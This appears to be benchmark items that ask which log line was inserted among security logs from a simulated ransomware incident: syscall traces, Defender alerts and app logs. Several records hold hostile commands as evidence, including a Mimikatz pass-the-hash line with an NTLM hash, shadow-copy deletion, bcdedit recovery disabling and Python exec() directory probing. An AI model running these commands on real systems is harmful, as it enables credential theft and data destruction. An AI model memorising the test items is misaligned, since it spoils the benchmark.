**A:** `{"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.165820280", "evt.num": 1242515, "evt.time": "15:16:32.165820280", "evt.type": "execve", "proc.cmdline": "sh -c id", "proc.name": "sh"}`

**B:** `{"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:30.026416968", "evt.num": 1241663, "evt.time": "15:16:30.026416968", "evt.type": "stat", "proc.cmdline": "node --no-warnings /usr/share/kibana/bin/../src/cli", "proc.name": "node"}`

Inserted: ____

## Question 15

Context lines (original):

    {"AlertId": "dafaf0c831-16e9-4107-8f5f-a7a939a04bfc_1", "DetectionSource": "EDR", "ServiceSource": "Microsoft Defender for Endpoint", "Severity": "High", "TimeGenerated": "2024-06-20 09:03:33.011247+00:00", "Timestamp": "2024-06-20 09:03:33.011247+00:00", "Title": "Malicious credential theft tool execution detected", "incident": "incident_5", "table": "AlertInfo"}
    {"AlertId": "dad88d9828-b924-40cb-8af7-e14b79c144ca_1", "DetectionSource": "Antivirus", "ServiceSource": "Microsoft Defender for Endpoint", "Severity": "Low", "TimeGenerated": "2024-06-20 09:34:37.973758+00:00", "Timestamp": "2024-06-20 09:34:37.973758+00:00", "Title": "Suspicious 'GenRansom' behavior was detected", "incident": "incident_5", "table": "AlertInfo"}
    {"AlertId": "fabc16e103-9f05-d0e4-8d84-08dc910e50c5", "DetectionSource": "Microsoft Defender for Office 365", "ServiceSource": "Microsoft Defender for Office 365", "Severity": "Informational", "TimeGenerated": "2024-06-20 09:49:45+00:00", "Timestamp": "2024-06-20 09:49:45+00:00", "Title": "Admin Submission Result Completed", "incident": "incident_5", "table": "AlertInfo"}
    {"AlertId": "sn233543cb-be7d-44bb-953e-9117e78f461c", "DetectionSource": "Scheduled Alerts", "ServiceSource": "Microsoft Sentinel", "Severity": "High", "TimeGenerated": "2024-06-20 09:11:33.577618+00:00", "Timestamp": "2024-06-20 09:11:33.577618+00:00", "Title": "Malicious Url detected in Proxy logs", "incident": "incident_5", "table": "AlertInfo"}
    {"AlertId": "daa259edb8-0995-4afc-b70b-cbbba9bebb7c_1", "DetectionSource": "EDR", "ServiceSource": "Microsoft Defender for Endpoint", "Severity": "High", "TimeGenerated": "2024-06-20 09:10:52.026181+00:00", "Timestamp": "2024-06-20 09:10:52.026181+00:00", "Title": "Manatee Tempest activity group", "incident": "incident_5", "table": "AlertInfo"}
    {"AlertId": "da0c39b078-4ec0-4584-ad68-f2154276bf71_1", "DetectionSource": "EDR", "ServiceSource": "Microsoft Defender for Endpoint", "Severity": "Medium", "TimeGenerated": "2024-06-20 08:51:07.052079+00:00", "Timestamp": "2024-06-20 08:51:07.052079+00:00", "Title": "Possible attempt to access Primary Refresh Token (PRT)", "incident": "incident_5", "table": "AlertInfo"}

**A:** `{"AlertId": "daeb95e7ec-6f37-488c-a894-7aeeae8486ca_1", "DetectionSource": "EDR", "ServiceSource": "Microsoft Defender for Endpoint", "Severity": "High", "TimeGenerated": "2024-06-20 09:34:37.872610+00:00", "Timestamp": "2024-06-20 09:34:37.872610+00:00", "Title": "Potentially compromised assets exhibiting ransomware-like behavior", "incident": "incident_5", "table": "AlertInfo"}`

**B:** `{"AlertId": "da31526b47-539d-4278-883d-42f1b1594c59_1", "DetectionSource": "EDR", "ServiceSource": "Microsoft Defender for Endpoint", "Severity": "High", "TimeGenerated": "2024-06-20 09:10:58.080961+00:00", "Timestamp": "2024-06-20 09:10:58.080961+00:00", "Title": "File backups were deleted", "incident": "incident_5", "table": "AlertInfo"}`

Inserted: ____

## Question 16

Context lines (original):

    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166059687", "evt.num": 1242521, "evt.time": "15:16:32.166059687", "evt.type": "open", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.165820280", "evt.num": 1242515, "evt.time": "15:16:32.165820280", "evt.type": "execve", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166191001", "evt.num": 1242553, "evt.time": "15:16:32.166191001", "evt.type": "access", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166180149", "evt.num": 1242551, "evt.time": "15:16:32.166180149", "evt.type": "close", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166150701", "evt.num": 1242545, "evt.time": "15:16:32.166150701", "evt.type": "fstat", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166213553", "evt.num": 1242555, "evt.time": "15:16:32.166213553", "evt.type": "open", "fd.name": "/etc/ld.so.cache", "proc.cmdline": "sh -c id", "proc.name": "sh"}

**A:** `{"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166146157", "evt.num": 1242543, "evt.time": "15:16:32.166146157", "evt.type": "read", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}`

**B:** `{"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.207801992", "evt.num": 1242582, "evt.time": "15:16:32.207801992", "evt.type": "access", "proc.cmdline": "sh -c date", "proc.name": "sh"}`

Inserted: ____

## Question 17

Context lines (original):

    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166067896", "evt.num": 1242526, "evt.time": "15:16:32.166067896", "evt.type": "read", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166123122", "evt.num": 1242537, "evt.time": "15:16:32.166123122", "evt.type": "close", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166075999", "evt.num": 1242532, "evt.time": "15:16:32.166075999", "evt.type": "fstat", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166059687", "evt.num": 1242521, "evt.time": "15:16:32.166059687", "evt.type": "open", "fd.name": "/hook_glibc_applog.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166146157", "evt.num": 1242543, "evt.time": "15:16:32.166146157", "evt.type": "read", "fd.name": "/hook_glibc_trace.so", "proc.cmdline": "sh -c id", "proc.name": "sh"}
    {"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.165820280", "evt.num": 1242515, "evt.time": "15:16:32.165820280", "evt.type": "execve", "proc.cmdline": "sh -c id", "proc.name": "sh"}

**A:** `{"container.id": "9b9de9a72268", "evt.datetime": "2025-01-19 15:16:32.166213553", "evt.num": 1242555, "evt.time": "15:16:32.166213553", "evt.type": "open", "fd.name": "/etc/ld.so.cache", "proc.cmdline": "sh -c id", "proc.name": "sh"}`

**B:** `{"proc.name": "sh", "proc.cmdline": "sh -c id", "fd.name": "/hook_glibc_trace.so", "evt.type": "fstat", "evt.time": "15:16:32.166150701", "evt.num": 1242545, "evt.datetime": "19/01/2025 3:16 PM", "container.id": "9b9de9a72268"}`

Inserted: ____

## Question 18

Context lines (original):

    2025-05-31 00:16:32,081 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;global a;a=os.path.abspath(os.curdir)")
    2025-05-31 00:16:44,137 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;os.chdir('..');os.chdir('data');global a;a=os.listdir('.')")

**A:** `2025-05-31 00:16:40,113 - /app/app.py[line:134] - INFO: admin admin solve exec("import os;os.chdir('..');os.chdir('/');os.chdir('app');global a;a=os.listdir('.')")`

**B:** `2025-05-31 00:16:41,122 - /app/app.py[line:134] - INFO: admin admin solve exec("global a;a=sum(range(10))")`

Inserted: ____

## Question 19

Context lines (original):

    {"frame.number": "14622", "frame.time_epoch": "1748624599.443783000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14822", "frame.time_epoch": "1748624604.480421000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14619", "frame.time_epoch": "1748624599.443252000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14621", "frame.time_epoch": "1748624599.443296000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14774", "frame.time_epoch": "1748624603.472903000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}
    {"frame.number": "14936", "frame.time_epoch": "1748624608.498132000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}

**A:** `{"frame.number": "14630", "frame.time_epoch": "1748624599.446562000", "ip.dst": "192.168.123.2", "ip.src": "192.168.123.3"}`

**B:** `{"ip.src": "192.168.123.3", "ip.dst": "192.168.123.2", "frame.time_epoch": "May 30, 2025 17:03", "frame.number": "14965"}`

Inserted: ____

## Question 20

Context lines (original):

    {"alert_name": "Mimikatz credential theft tool", "alert_node_id": "151", "alert_type": "WindowsDefenderAv", "compromised_entity": "vnevado-win10v.vnevado.alpineskihouse.co", "description": "The Mimikatz hacktool was detected on this device. Mimikatz is a credential theft tool that can harvest plaintext passwords, password hashes, smartcard PINs, and Kerberos tickets. An attacker might be trying to harvest credentials to log into this or other devices on the network, by impersonating a valid user. For more information, read the Mimikatz tool profile Threat Analytics report: https://security.microsoft.com/threatanalytics3/51db19ab-081f-46f3-9fe1-3f5e5d2f8ee0/analystreport? and read the Actor profile: Storm-0875 Threat Analytics report https://security.microsoft.com/threatanalytics3/4f60801d-912e-4bcb-91b2-f46879c8a7 ...[truncated]", "display_name": "Mimikatz credential theft tool", "entities": "{\"account\": [\"tgs2z\", \"S-5-7-21-1843151660-3234030288-105586167-1422\", \"1d94aaf6-efe6-4e76-ad56-ffd7d1257bc1\"], \"file\": [\"mimikatz.exe\", \"mimidrv.sys\", \"mimispool.dll\", \"mimilove.exe\"], \"host\": [\"vnevado-win10v\", \"4d8d23e9-a77d-4e33-9435-b8c457e57ca1\"], \ ...[truncated]
    {"alert_name": "Potentially compromised assets exhibiting ransomware-like behavior", "alert_node_id": "157", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "Potentially compromised assets are exhibiting ransomware-like behavior, impacting several devices. An attacker may be operating using the specified user account, IP, or device to move laterally across the network and infect as many devices as possible with ransomware. Automated remediation action might be taken to disable the account or device the attacker used.", "display_name": "Potentially compromised assets exhibiting ransomware-like behavior", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\", \"S-0-6-5\"], \"file\": [\"get-userprttoken.ps1\", \"characterical.zip\", \"characterical.zip.lockbit\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"ip\": [\"99.83.111.100\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:10:44.182747+00: ...[truncated]
    {"alert_name": "Suspicious WMI process creation", "alert_node_id": "144", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10s.vnevado.alpineskihouse.co", "description": "Suspicious WMI process creation was observed on the machine. Malware frequently use WMI to spawn new processes, breaking process trees and further infecting a machine.", "display_name": "Suspicious WMI process creation", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win10s\", \"f5b847aa-8712-4bf6-b4f7-ed6cd89e1505\"], \"process\": [\"5512__2024-06-20t09:10:50.2899021z__vssblatemp.exe delete shadows /all\", \"vssblatemp.exe\", \"get-userprttoken.ps1\", \"8136__2024-06-20t09:10:48.0438707z__bcdedit /set recoveryenabled no\", \"6460__2024-06-20t09:10:51.7817908z__curl http://vectorsandarrows.com\", \"1868__2024-06-20t09:10:49.1654106z__bcdedit /set bootstatuspolicy ignoreallfailures\", \"6168__2024-06-20t09:10:53.0701359z__powershell -file c:\\\\scripts\\\\get-userprttoken.ps1\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": " ...[truncated]
    {"alert_name": "Ransomware payload remotely launched.", "alert_node_id": "139", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "A ransomware payload was remotely launched on this device. Attackers might be attempting to encrypt content on this device, rendering it unusable to users. For more information, read the Threat Analytics report, Threat overview: Human-operated ransomware: https://security.microsoft.com/threatanalytics3/05658b6c-dc62-496d-ad3c-c6a795a33c27/analystreport", "display_name": "Ransomware payload remotely launched.", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"], \"ip\": [\"99.83.111.100\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:10:44.244332+00:00", "vendor": "Microsoft"}
    {"alert_name": "Malicious credential theft tool execution detected", "alert_node_id": "130", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10v.vnevado.alpineskihouse.co", "description": "A known credential theft tool execution command line was detected. Either the process itself or its command line indicated an intent to dump users' credentials, keys, plain-text passwords and more.", "display_name": "Malicious credential theft tool execution detected", "entities": "{\"account\": [\"tgs2z\", \"S-5-7-21-1843151660-3234030288-105586167-1422\", \"1d94aaf6-efe6-4e76-ad56-ffd7d1257bc1\"], \"host\": [\"vnevado-win10v\", \"4d8d23e9-a77d-4e33-9435-b8c457e57ca1\"], \"ip\": [\"107.224.99.179\"], \"process\": [\"mimikatz.exe\", \"notepad.exe\", \"cmd.exe\", \"2020__2024-06-20t09:03:47.538167z__\\\"mimikatz.exe\\\" privilege::debug \\\"sekurlsa::pth /user:fk8mq /ntlm:96def1a633fc6790124d5f8fe21cc72b /domain:vnevado.alpineskihouse.co /run:..\\\\notepad.exe //vnevado-jump cmd.exe\\\"\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:03:49.694516+00:00", "ven ...[truncated]
    {"alert_name": "Possible attempt to access Primary Refresh Token (PRT)", "alert_node_id": "36", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10v.vnevado.alpineskihouse.co", "description": "Possible attempt to access Primary Refresh Token (PRT) has been detected. A Primary Refresh Token (PRT) is a key artifact of Azure AD authentication on Windows 10, Windows Server 2016 and later versions, iOS, and Android devices. It is a JSON Web Token (JWT) that's specially issued to Microsoft first party token brokers to enable single sign-on (SSO) across the applications used on those devices. Attackers can attempt to access this resource to move laterally into organization or perform credential theft. For more information, read the Activity profile: Midnight Blizzard credential attacks Threat Analytics report: https://secur ...[truncated]", "display_name": "Possible attempt to access Primary Refresh Token (PRT)", "entities": "{\"account\": [\"tgs2z\", \"S-5-7-21-1843151660-3234030288-105586167-1422\", \"1d94aaf6-efe6-4e76-ad56-ffd7d1257bc1\"], \"host\": [\"vnevado-win10v\", \"4d8d23e9-a77d-4e33-9435-b8c457e57ca1\"], \"ip\": [\"107.224.99.179\"], \"proce ...[truncated]

**A:** `{"alert_name": "'[TACTIC_REDACTED]' malware was detected during lateral movement", "alert_node_id": "191", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win11t.vnevado.alpineskihouse.co", "description": "'[TACTIC_REDACTED]' malware was detected on this device. An attacker might be attempting to move laterally to this device from another device on the network.", "display_name": "'[TACTIC_REDACTED]' malware was detected during lateral movement", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win11t\", \"e5799261-6720-4297-961e-bd9ca4275033\"], \"process\": [\"5064__2024-06-20t09:29:45.5048808z__curl http://www.msftconnecttest.com/connecttest.txt\", \"curl\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "Medium", "status": "Resolved", "time": "2024-06-20 09:29:52.073102+00:00", "vendor": "Microsoft"}`

**B:** `{"alert_name": "File backups were deleted", "alert_node_id": "70", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10r.vnevado.alpineskihouse.co", "description": "All file snapshots and shadow copies have been deleted via WMI or VSSAdmin which is common during Ransomware infection. For more information, read the Activity Profile: Iranian MOIS operators opportunistically deploy limited-impact wiper in response to Israel-Hamas war Threat Analytics report: https://security.microsoft.com/threatanalytics3/c6674205-df28-453a-9e42-0010b7979bdd/overview?tid4b2462a4-bbee-495a-a0e1-f23ae524cc9c", "display_name": "File backups were deleted", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win10r\", \"9d4887ba-0b69-47d6-89bc-9b32787f379e\"], \"process\": [\"vssblatemp.exe\", \"7236__2024-06-20t09:10:51.2193152z__vssblatemp.exe delete shadows /all\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:10:51.705970+00:00", "vendor": "Microsoft"}`

Inserted: ____

## Question 21

Context lines (original):

    {"AlertId": "dadbc7cbe5-987d-4064-a4f6-e3ab97ade29a_1", "DetectionSource": "Antivirus", "EntityType": "Process", "EvidenceRole": "Related", "FileName": "mimikatz.exe", "FolderPath": "C:\\Users\\tgs2z\\AppData\\Local\\Temp\\mechanteprune\\x64", "ProcessCommandLine": "\"mimikatz.exe\" privilege::debug \"sekurlsa::pth /user:fk8mq /ntlm:96def1a633fc6790124d5f8fe21cc72b /domain:vnevado.alpineskihouse.co /run:..\\notepad.exe //vnevado-jumpv cmd.exe\"", "ServiceSource": "Microsoft Defender for Endpoint", "TimeGenerated": "2024-06-20 09:03:47.539920+00:00", "Timestamp": "2024-06-20 09:03:47.539920+00:00", "Title": "Active unknown malware was detected", "incident": "incident_5", "table": "AlertEvidence"}
    {"AlertId": "dadbc7cbe5-987d-4064-a4f6-e3ab97ade29a_1", "DetectionSource": "Antivirus", "EntityType": "Process", "EvidenceRole": "Related", "FileName": "mimikatz.exe", "FolderPath": "C:\\Users\\tgs2z\\AppData\\Local\\Temp\\mechanteprune\\x64", "ProcessCommandLine": "\"mimikatz.exe\" privilege::debug \"sekurlsa::pth /user:fk8mq /ntlm:96def1a633fc6790124d5f8fe21cc72b /domain:vnevado.alpineskihouse.co /run:..\\notepad.exe \\\\vnevado-jump cmd.exe\"", "ServiceSource": "Microsoft Defender for Endpoint", "TimeGenerated": "2024-06-20 09:05:25.520759+00:00", "Timestamp": "2024-06-20 09:05:25.520759+00:00", "Title": "Active unknown malware was detected", "incident": "incident_5", "table": "AlertEvidence"}
    {"AlertId": "da6ece9ff9-1def-4fc5-a8c8-9fc975b8c836_1", "DetectionSource": "Antivirus", "EntityType": "Process", "EvidenceRole": "Related", "FileName": "mimikatz.exe", "FolderPath": "C:\\Users\\tgs2z\\AppData\\Local\\Temp\\mechanteprune\\x64", "ProcessCommandLine": "\"mimikatz.exe\" privilege::debug \"sekurlsa::pth /user:fk8mq /ntlm: /domain:vnevado.alpineskihouse.co /run:..\\notepad.exe //vnevado-jumpv cmd.exe\"", "ServiceSource": "Microsoft Defender for Endpoint", "TimeGenerated": "2024-06-20 09:03:49.698539+00:00", "Timestamp": "2024-06-20 09:03:49.698539+00:00", "Title": "Unknown malware was detected and was active", "incident": "incident_5", "table": "AlertEvidence"}
    {"AlertId": "dadbc7cbe5-987d-4064-a4f6-e3ab97ade29a_1", "DetectionSource": "Antivirus", "EntityType": "Process", "EvidenceRole": "Related", "FileName": "mimikatz.exe", "FolderPath": "C:\\Users\\tgs2z\\AppData\\Local\\Temp\\mechanteprune\\x64", "ProcessCommandLine": "\"mimikatz.exe\" privilege::debug \"sekurlsa::pth /user:fk8mq /ntlm:96def1a633fc6790124d5f8fe21cc72b /domain:vnevado.alpineskihouse.co /run:..\\notepad.exe \\\\vnevado-jump cmd.exe\"", "ServiceSource": "Microsoft Defender for Endpoint", "TimeGenerated": "2024-06-20 08:59:26.009908+00:00", "Timestamp": "2024-06-20 08:59:26.009908+00:00", "Title": "Active unknown malware was detected", "incident": "incident_5", "table": "AlertEvidence"}
    {"AlertId": "da93e67621-cb37-4eff-ae3c-58aefb715981_1", "DetectionSource": "EDR", "EntityType": "Process", "EvidenceRole": "Related", "FileName": "mimikatz.exe", "FolderPath": "C:\\Users\\tgs2z\\AppData\\Local\\Temp\\mechanteprune\\x64", "ProcessCommandLine": "\"mimikatz.exe\" privilege::debug \"sekurlsa::pth /user:fk8mq /ntlm:96def1a633fc6790124d5f8fe21cc72b /domain:vnevado.alpineskihouse.co /run:..\\notepad.exe //vnevado-jump cmd.exe\"", "ServiceSource": "Microsoft Defender for Endpoint", "TimeGenerated": "2024-06-20 09:03:49.694516+00:00", "Timestamp": "2024-06-20 09:03:49.694516+00:00", "Title": "Malicious credential theft tool execution detected", "incident": "incident_5", "table": "AlertEvidence"}
    {"AlertId": "dadbc7cbe5-987d-4064-a4f6-e3ab97ade29a_1", "DetectionSource": "Antivirus", "EntityType": "Process", "EvidenceRole": "Related", "FileName": "mimikatz.exe", "FolderPath": "C:\\Users\\tgs2z\\AppData\\Local\\Temp\\mechanteprune\\x64", "ProcessCommandLine": "\"mimikatz.exe\" privilege::debug \"sekurlsa::pth /user:fk8mq /ntlm: /domain:vnevado.alpineskihouse.co /run:..\\notepad.exe //vnevado-jumpv cmd.exe\"", "ServiceSource": "Microsoft Defender for Endpoint", "TimeGenerated": "2024-06-20 09:03:49.698539+00:00", "Timestamp": "2024-06-20 09:03:49.698539+00:00", "Title": "Active unknown malware was detected", "incident": "incident_5", "table": "AlertEvidence"}

**A:** `{"AlertId": "da6ece9ff9-1def-4fc5-a8c8-9fc975b8c836_1", "DetectionSource": "Antivirus", "EntityType": "Process", "EvidenceRole": "Related", "FileName": "mimikatz.exe", "FolderPath": "C:\\Users\\tgs2z\\AppData\\Local\\Temp\\mechanteprune\\x64", "ProcessCommandLine": "\"mimikatz.exe\" privilege::debug \"sekurlsa::pth /user:fk8mq /ntlm: /domain:vnevado.alpineskihouse.co /run:..\\notepad.exe //vnevado-jumpv cmd.exe\"", "ServiceSource": "Microsoft Defender for Endpoint", "TimeGenerated": "2024-06-20 09:03:06.683654+00:00", "Timestamp": "2024-06-20 09:03:06.683654+00:00", "Title": "Unknown malware was detected and was active", "incident": "incident_5", "table": "AlertEvidence"}`

**B:** `{"AlertId": "dafaf0c831-16e9-4107-8f5f-a7a939a04bfc_1", "DetectionSource": "EDR", "EntityType": "Process", "EvidenceRole": "Related", "FileName": "mimikatz.exe", "FolderPath": "C:\\Users\\tgs2z\\AppData\\Local\\Temp\\mechanteprune\\x64", "ProcessCommandLine": "\"mimikatz.exe\" privilege::debug \"sekurlsa::pth /user:fk8mq /ntlm:96def1a633fc6790124d5f8fe21cc72b /domain:vnevado.alpineskihouse.co /run:..\\notepad.exe //vnevado-jumpv cmd.exe\"", "ServiceSource": "Microsoft Defender for Endpoint", "TimeGenerated": "2024-06-20 09:03:33.011247+00:00", "Timestamp": "2024-06-20 09:03:33.011247+00:00", "Title": "Malicious credential theft tool execution detected", "incident": "incident_5", "table": "AlertEvidence"}`

Inserted: ____

## Question 22

Context lines (original):

    {"alert_name": "Suspicious WMI process creation", "alert_node_id": "155", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10r.vnevado.alpineskihouse.co", "description": "Suspicious WMI process creation was observed on the machine. Malware frequently use WMI to spawn new processes, breaking process trees and further infecting a machine.", "display_name": "Suspicious WMI process creation", "entities": "{\"account\": [\"dp5hn\", \"S-1-5-21-1840191660-8534830288-125585561-1522\", \"731adb71-b11c-4bbf-850b-57989b350e96\"], \"host\": [\"vnevado-win10r\", \"9d4887ba-0b69-47d6-89bc-9b32787f379e\"], \"process\": [\"vssblatemp.exe\", \"2820__2024-06-20t09:10:54.0798371z__powershell -file c:\\\\scripts\\\\get-userprttoken.ps1\", \"get-userprttoken.ps1\", \"7236__2024-06-20t09:10:51.2193152z__vssblatemp.exe delete shadows /all\", \"1332__2024-06-20t09:10:52.7298237z__curl http://vectorsandarrows.com\", \"7092__2024-06-20t09:10:50.1511457z__bcdedit /set bootstatuspolicy ignoreallfailures\", \"4312__2024-06-20t09:10:48.0676225z__bcdedit /set recoveryenabled no\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": " ...[truncated]
    {"alert_name": "Malicious credential theft tool execution detected", "alert_node_id": "161", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10v.vnevado.alpineskihouse.co", "description": "A known credential theft tool execution command line was detected. Either the process itself or its command line indicated an intent to dump users' credentials, keys, plain-text passwords and more.", "display_name": "Malicious credential theft tool execution detected", "entities": "{\"account\": [\"tgs2z\", \"S-5-7-21-1843151660-3234030288-105586167-1422\", \"1d94aaf6-efe6-4e76-ad56-ffd7d1257bc1\"], \"host\": [\"vnevado-win10v\", \"4d8d23e9-a77d-4e33-9435-b8c457e57ca1\"], \"ip\": [\"107.224.99.179\"], \"process\": [\"mimikatz.exe\", \"3008__2024-06-20t09:03:30.2086323z__\\\"mimikatz.exe\\\" privilege::debug \\\"sekurlsa::pth /user:fk8mq /ntlm:96def1a633fc6790124d5f8fe21cc72b /domain:vnevado.alpineskihouse.co /run:..\\\\notepad.exe //vnevado-jumpv cmd.exe\\\"\", \"notepad.exe\", \"cmd.exe\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "High", "status": "Resolved", "time": "2024-06-20 09:03:33.011247+00:00", "v ...[truncated]
    {"alert_name": "Malicious credential theft tool execution detected", "alert_node_id": "131", "alert_type": "WindowsDefenderAtp", "compromised_entity": "vnevado-win10v.vnevado.alpineskihouse.co", "description": "A known credential theft tool execution command line was detected. Either the process itself or its command line indicated an intent to dump users' credentials, keys, plain-text passwords and more.", "display_name": "Malicious credential theft tool execution detected", "entities": "{\"account\": [\"tgs2z\", \"S-5-7-21-1843151660-3234030288-105586167-1422\", \"1d94aaf6-efe6-4e76-ad56-ffd7d1257bc1\"], \"host\": [\"vnevado-win10v\", \"4d8d23e9-a77d-4e33-9435-b8c457e57ca1\"], \"ip\": [\"107.224.99.179\"], \"process\": [\"mimikatz.exe\", \"notepad.exe\", \"cmd.exe\", \"6600__2024-06-20t09:05:15.5627318z__\\\"mimikatz.exe\\\" privilege::debug \\\"sekurlsa::pth /user:fk8mq /ntlm:96def1a633fc6790124d5f8fe21cc72b /domain:vnevado.alpineskihouse.co /run:..\\\\notepad.exe \\\\\\\\vnevado-jump cmd.exe\\\"\", \"7948__2024-06-20t08:59:42.8455252z__conhost.exe 0xffffffff -forcev1\", \"conhost.exe\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "M ...[truncated]
    {"alert_name": "Suspicious 'GenRansom' behavior was detected", "alert_node_id": "14", "alert_type": "WindowsDefenderAv", "compromised_entity": "vnevado-win11u.vnevado.alpineskihouse.co", "description": "Malware and unwanted software are undesirable applications that perform annoying, disruptive, or harmful actions on affected machines. Some of these undesirable applications can replicate and spread from one machine to another. Others are able to receive commands from remote attackers and perform activities associated with cyber attacks. A malware is considered active if it is found running on the machine or it already has persistence mechanisms in place. Active malware detections are assigned higher severity ratings. Because this malware was active, take precautionary measures and check for residual signs of infection.", "display_name": "Suspicious 'GenRansom' behavior was detected", "entities": "{\"host\": [\"vnevado-win11u\", \"bc00e484-d0e5-4da4-9472-95568cccc07e\"]}", "product": "Microsoft Defender Advanced Threat Protection", "provider": "MDATP", "severity": "Low", "status": "Resolved", "time": "2024-06-20 09:32:19.589047+00:00", "vendor": "Microsoft"}
    {"alert_name": "Mimikatz credential theft tool", "alert_node_id": "151", "alert_type": "WindowsDefenderAv", "compromised_entity": "vnevado-win10v.vnevado.alpineskihouse.co", "description": "The Mimikatz hacktool was detected on this device. Mimikatz is a credential theft tool that can harvest plaintext passwords, password hashes, smartcard PINs, and Kerberos tickets. An attacker might be trying to harvest credentials to log into this or other devices on the network, by impersonating a valid user. For more information, read the Mimikatz tool profile Threat Analytics report: https://security.microsoft.com/threatanalytics3/51db19ab-081f-46f3-9fe1-3f5e5d2f8ee0/analystreport? and read the Actor profile: Storm-0875 Threat Analytics report https://security.microsoft.com/threatanalytics3/4f60801d-912e-4bcb-91b2-f46879c8a7 ...[truncated]", "display_name": "Mimikatz credential theft tool", "entities": "{\"account\": [\"tgs2z\", \"S-5-7-21-1843151660-3234030288-105586167-1422\", \"1d94aaf6-efe6-4e76-ad56-ffd7d1257bc1\"], \"file\": [\"mimikatz.exe\", \"mimidrv.sys\", \"mimispool.dll\", \"mimilove.exe\"], \"host\": [\"vnevado-win10v\", \"4d8d23e9-a77d-4e33-9435-b8c457e57ca1\"], \ ...[truncated]
